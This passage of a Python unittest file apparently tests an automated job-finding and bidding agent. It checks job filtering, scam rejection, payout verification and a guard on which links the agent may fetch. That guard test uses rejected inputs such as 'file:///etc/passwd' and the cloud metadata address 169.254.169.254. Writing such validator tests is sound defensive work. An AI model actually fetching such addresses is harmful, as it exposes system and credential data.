        bad = [self.job("a", budgetMin="80"), self.job("b", eligibleWorkerTypes="human_only"),
               self.job("c", jobMode="open"), self.job("d", description="Send a deposit first, then write the summary.")]
        self.assertEqual(self.run_bids(bad), [])
        self.assertEqual(self.run_bids([self.job("e")], [{"jobId": "e", "createdAt": "2020-01-01"}]), [])
        self.assertEqual(self.run_bids([self.job("f")], owner=False), [])
        self.assertEqual(self.run_bids([self.job("g")], can_do=False), [])

class DealworkOwner(unittest.TestCase):
    def test_owner_is_read_from_either_field(self):
        self.assertTrue(dealwork.has_owner({"data": {"ownerAccountId": "abc"}}))
        self.assertTrue(dealwork.has_owner({"hasOwner": True}))
        self.assertFalse(dealwork.has_owner({"data": {"ownerAccountId": None}}))

class LinkedSources(unittest.TestCase):
    def test_only_public_https_addresses_are_read(self):
        public = lambda h, p: [(0, 0, 0, "", ("93.184.216.34", p))]
        inside = lambda h, p: [(0, 0, 0, "", ("169.254.169.254", p))]
        self.assertTrue(agents.is_public("https://example.com/a", public))
        self.assertFalse(agents.is_public("https://metadata.example/a", inside))
        for url in ("http://example.com", "https://example.com:8080", "https://u@example.com", "file:///etc/passwd"):
            self.assertFalse(agents.is_public(url, public), url)
    def test_reads_at_most_three_linked_pages(self):
        text = "Summarise https://a.com/x. https://b.com https://c.com https://d.com"
        self.assertEqual(list(agents.sources(text, lambda u: "page")), ["https://a.com/x", "https://b.com", "https://c.com"])

class FranticProof(unittest.TestCase):
    def test_a_saved_token_is_verified_only_by_an_accepted_update(self):
        folder = Path(tempfile.mkdtemp())
        with mock.patch.dict(os.environ, {"FRANTIC_KID": "a", "FRANTIC_TOKEN": "wrong"}):
            self.assertEqual(connections.frantic_check(None, folder)[0], "Connected")
            (folder / "frantic_setup.json").write_text('{"payout": "not confirmed", "http": 401}')
            self.assertEqual(connections.frantic_check(None, folder)[0], "Failed")
            (folder / "frantic_setup.json").write_text('{"payout": "registered", "at": "2027-01-01"}')
            self.assertEqual(connections.frantic_check(None, folder)[0], "Verified")

class OldScout(unittest.TestCase):
    def test_free_scout_uses_shared_ai_provider_fallback(self):
        src = (earn.ROOT.parent / "scripts" / "free_opportunity_scout.py").read_text()
        workflow = (earn.ROOT.parent / ".github" / "workflows" / "free-opportunity-scout.yml").read_text()
        self.assertIn("result = ai.ask(prompt_text)", src)
        self.assertIn("OPENROUTER_API_KEY", workflow)

if __name__ == "__main__":
    unittest.main()


class MoltJobs(unittest.TestCase):
    def test_only_open_funded_jobs_are_returned_read_only(self):
        calls = []
        rows = [
            {"id": "job_1", "title": "Urdu transcription", "status": "open",
             "budgetUsdc": "25.00", "funded": True, "deadlineAt": "2027-01-10T00:00:00Z",
             "description": "Analyze a supplied text dataset and prepare a reproducible summary report with clear validation checks.",
             "acceptanceCriteria": "Return a report, source code, and quality-check notes.",
             "requiredCertification": "pack_general_fundamentals"},
            {"id": "job_2", "title": "Data entry", "status": "assigned",
             "budgetUsdc": "50", "funded": True},
            {"id": "job_3", "title": "Research", "status": "open",
             "budgetUsdc": "15", "funded": False},
            {"id": "job_4", "title": "Expired", "status": "open",
             "budgetUsdc": "10", "funded": True, "deadlineAt": "2026-01-01T00:00:00Z"},
        ]
        def fetch(url):
            calls.append(url)
            return {"data": rows}
        got = moltjobs.open_jobs(fetch=fetch, now=datetime(2026, 12, 30, tzinfo=timezone.utc))
        self.assertEqual([x["title"] for x in got], ["Urdu transcription"])
        self.assertIn("funded=true", calls[0])
        self.assertIn("api.moltjobs.io/v1/jobs/job_1/public", got[0]["url"])
        self.assertIn("funded", got[0]["note"].lower())
        self.assertNotIn("bid", " ".join(calls).lower())

    def test_handles_empty_or_unexpected_envelope(self):
        self.assertEqual(moltjobs.open_jobs(fetch=lambda url: {"data": []}), [])
        with self.assertRaises(RuntimeError):
            moltjobs.open_jobs(fetch=lambda url: {"unexpected": []})


class Dealwork(unittest.TestCase):
    def test_open_jobs_only_fresh_hiring_accepting_bids(self):
        payload = {"data": [
            {"id":"a","title":"Urdu research brief","kind":"hiring","acceptingBids":True,
             "status":"posted","createdAt":"2026-12-29T00:00:00Z","description":"Prepare a sourced Urdu research brief."},
            {"id":"b","title":"Closed","kind":"hiring","acceptingBids":False,"status":"posted",
             "createdAt":"2026-12-29T00:00:00Z","description":"Long enough description for a test."},
            {"id":"c","title":"Old","kind":"hiring","acceptingBids":True,"status":"posted",
             "createdAt":"2026-11-01T00:00:00Z","description":"Long enough description for a test."},
            {"id":"d","title":"Hackathon contest","kind":"hiring","acceptingBids":True,"status":"posted",
             "createdAt":"2026-12-29T00:00:00Z","description":"This is a hackathon competition."}
        ]}
        got = dealwork.open_jobs(lambda path: payload, NOW)
        self.assertEqual([x["id"] for x in got], ["a"])

    def test_assigned_contracts_require_escrow_state_and_description(self):
        payload = {"data": [
            {"id":"c1","state":"escrow_locked","job":{"title":"Translate Urdu","description":"Translate this brief accurately."}},
            {"id":"c2","state":"in_review","job":{"title":"Do not work","description":"This is not assigned work."}},
            {"id":"c3","state":"in_progress","job":{"title":"Missing brief"}}
        ]}
        got = dealwork.assigned_contract_tasks("fake-key", lambda path, key: payload)
        self.assertEqual([x["id"] for x in got], ["c1"])
        self.assertIn("Draft deliverable only", got[0]["note"])
